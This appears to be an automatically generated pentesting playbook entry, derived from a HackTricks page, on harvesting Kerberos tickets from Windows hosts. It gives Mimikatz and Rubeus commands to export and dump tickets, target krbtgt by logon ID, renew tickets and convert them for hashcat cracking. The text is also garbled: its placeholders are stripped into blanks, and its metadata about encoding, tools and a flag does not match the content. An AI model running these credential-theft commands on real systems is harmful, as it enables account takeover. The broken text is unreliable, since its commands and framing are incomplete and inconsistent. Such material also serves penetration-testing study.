# Harvesting tickets from Windows

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E0FF26D30C93C409`
> Repository: shishirsub10/hacktricks
> Original path: network-services-pentesting/pentesting-kerberos-88/harvesting-tickets-from-windows.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/pentesting-kerberos-88/harvesting-tickets-from-windows.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

Mimikatz is a versatile tool that can interact with Windows security. It's used not only for extracting tickets but also for various other security-related operations.

## Concept

Mimikatz is a versatile tool that can interact with Windows security. It's used not only for extracting tickets but also for various other security-related operations.

## Objective

Reproduce the documented solution for Harvesting tickets from Windows and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Mimikatz
- Rubeus

## Tools

file, hashcat

## Phases

### analysis: Mimikatz

Mimikatz is a versatile tool that can interact with Windows security. It's used not only for extracting tickets but also for various other security-related operations.

```bash
# Extracting tickets using Mimikatz
sekurlsa::tickets /export
```

### analysis: Rubeus

Rubeus is a tool specifically tailored for Kerberos interaction and manipulation. It's used for ticket extraction and handling, as well as other Kerberos-related activities. When using these commands, ensure to replace placeholders like and with the actual Base64 encoded ticket and Logon ID respectively. These tools provide extensive functionality for managing tickets and interacting with the security mechanisms of Windows.

**Expected:** # Dumping all tickets using Rubeus
.\Rubeus dump
[IO.File]::WriteAllBytes("ticket.kirbi", [Convert]::FromBase64String(""))

# Listing all tickets
.\Rubeus.exe triage

# Dumping a specific ticket by LUID
.\Rubeus.exe dump /service:krbtgt /luid: /nowrap
[IO.File]::WriteAllBytes("ticket.kirbi", [Convert]::FromBase64String(""))

# Renewing a ticket
.\Rubeus.exe renew /ticket:

# Converting a ticket to hashcat format for offline cracking
.\Rubeus.exe hash /ticket:

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `network-services-pentesting/pentesting-kerberos-88/harvesting-tickets-from-windows.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/pentesting-kerberos-88/harvesting-tickets-from-windows.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
